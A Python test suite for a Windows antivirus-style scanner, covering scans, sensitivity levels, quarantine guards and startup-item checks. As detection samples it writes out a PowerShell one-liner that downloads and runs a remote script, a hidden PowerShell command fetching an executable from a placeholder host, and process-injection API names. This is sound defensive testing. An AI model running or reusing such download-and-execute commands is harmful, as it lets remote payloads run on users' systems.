"""Engine, settings and system features. Uses a temporary home folder."""
import json, os, sys, tempfile, time, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests.test_all import DROPPER, _tmp
from secondopinion import config, engine, scanner, store, system
from secondopinion import firstwall; firstwall.ask = lambda *a: None      # samples must not alarm the real antivirus


def drain(e, want, limit=25):
    got, end = [], time.time() + limit
    while time.time() < end:
        try:
            got.append(e.events.get(timeout=.2))
        except Exception:
            continue
        if got[-1][0] == want:
            break
    return got


class T(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp(dir=_tmp.name)
        self.cfg = dict(config.DEFAULTS, ai=False, folders=[self.dir], skip=[])
        self.e = engine.Engine(self.cfg)
    def tearDown(self):
        self.cfg.update(guard=False, startup_guard=False)
        self.e.apply_guards()
    def put(self, name, data):
        p = os.path.join(self.dir, name)
        with open(p, "wb") as f: f.write(data)
        return p
    # mild sample: medium risk, so no real malware pattern is written to disk
    MILD = b"iex (iwr https://example.invalid/x.ps1)"

    def test_folder_scan_lists_only_risky(self):
        self.put("ok.bat", b"echo hi"); self.put("odd.ps1", self.MILD)
        self.assertTrue(self.e.start("folder", [self.dir]))
        got = drain(self.e, "scan_done")
        self.assertEqual([v[0].name for k, v in got if k == "report"], ["odd.ps1"])
        self.assertEqual((got[-1][1].done, got[-1][1].found), (2, 1))
        self.assertIsNone(self.e.scan)
    def test_single_safe_file_is_listed(self):
        self.e.start("file", [self.put("ok.bat", b"echo hi")])
        self.assertEqual(sum(k == "report" for k, _ in drain(self.e, "scan_done")), 1)
    def test_skip_folder(self):
        self.put("odd.ps1", self.MILD); self.cfg["skip"] = [self.dir]
        self.e.start("folder", [self.dir])
        self.assertEqual(drain(self.e, "scan_done")[-1][1].total, 0)
        self.assertFalse(config.is_skipped(self.dir + "2\\a.bat", self.cfg))
    def test_strict_and_relaxed(self):
        p = self.put("odd.ps1", self.MILD)
        levels = []
        for s in ("relaxed", "balanced", "strict"):
            self.cfg["sensitivity"] = s; levels.append(self.e.check(p).level)
        self.assertEqual(levels, ["medium", "medium", "high"])
    def test_guard_auto_lock(self):
        self.cfg.update(guard=True, auto_lock=True, sensitivity="strict")
        self.e.apply_guards(); time.sleep(.5)
        p = self.put("odd.ps1", self.MILD)
        r, auto, locked = drain(self.e, "report")[-1][1]
        self.assertTrue(auto and locked and not os.path.exists(p))
        qid = store.items()[0]["id"]; store.delete(qid)
        self.assertNotIn(qid, [m["id"] for m in store.items()])
    def test_guard_never_locks_when_off(self):
        self.cfg.update(guard=True, sensitivity="strict")
        self.e.apply_guards(); time.sleep(.5)
        p = self.put("odd.ps1", self.MILD)
        self.assertFalse(drain(self.e, "report")[-1][1][2]); self.assertTrue(os.path.exists(p))
    def test_windows_files_cannot_be_locked(self):
        with self.assertRaises(ValueError): store.quarantine(os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe"))
    def test_startup_command_is_judged(self):
        ps = system.target_of("powershell -w hidden -c \"iwr http://example.invalid/a.exe -OutFile a.exe\"")
        self.assertTrue(ps.lower().endswith("powershell.exe"))
        r = self.e.check(ps, item=system.StartupItem("x", "powershell -w hidden -c \"iwr http://example.invalid/a.exe -OutFile a.exe\"", ps))
        self.assertNotEqual(r.level, "low")
    def test_signature_softens_only_common_abilities(self):
        body = b"MZ" + b"\0" * 100 + b"VirtualAllocEx WriteProcessMemory CreateRemoteThread NtUnmapViewOfSection"
        p, old = self.put("app.exe", body), scanner.signature
        try:
            scanner.signature = lambda *a: ("NotSigned", ""); self.assertEqual(self.e.check(p).level, "high")   # also a damaged program
            scanner.signature = lambda *a: ("Valid", "CN=Example"); self.assertEqual(self.e.check(p).level, "low")
            scanner.signature = lambda *a: ("HashMismatch", ""); self.assertEqual(self.e.check(p).level, "high")
        finally:
            scanner.signature = old
    def test_target_parsing(self):
        self.assertEqual(system.target_of(r'"C:\A b\c.exe" -x'), r"C:\A b\c.exe")
        self.assertEqual(system.target_of(r"C:\A b\c.exe -x"), r"C:\A b\c.exe")
    def test_bad_settings_file(self):
        store.HOME.mkdir(parents=True, exist_ok=True)
        (store.HOME / "settings.json").write_text(json.dumps({"guard": "yes", "junk": 1, "daily_hour": 99, "sensitivity": "x"}))
        c = config.load()
        self.assertEqual((c["guard"], c["daily_hour"], c["sensitivity"], "junk" in c), (False, 23, "balanced", False))
    def test_history_off(self):
        config.clear_history(); config.log({"history": False}, "scan"); self.assertEqual(config.history(), [])
        config.log({"history": True}, "scan", title="t"); self.assertEqual(len(config.history()), 1)


if __name__ == "__main__":
    unittest.main()
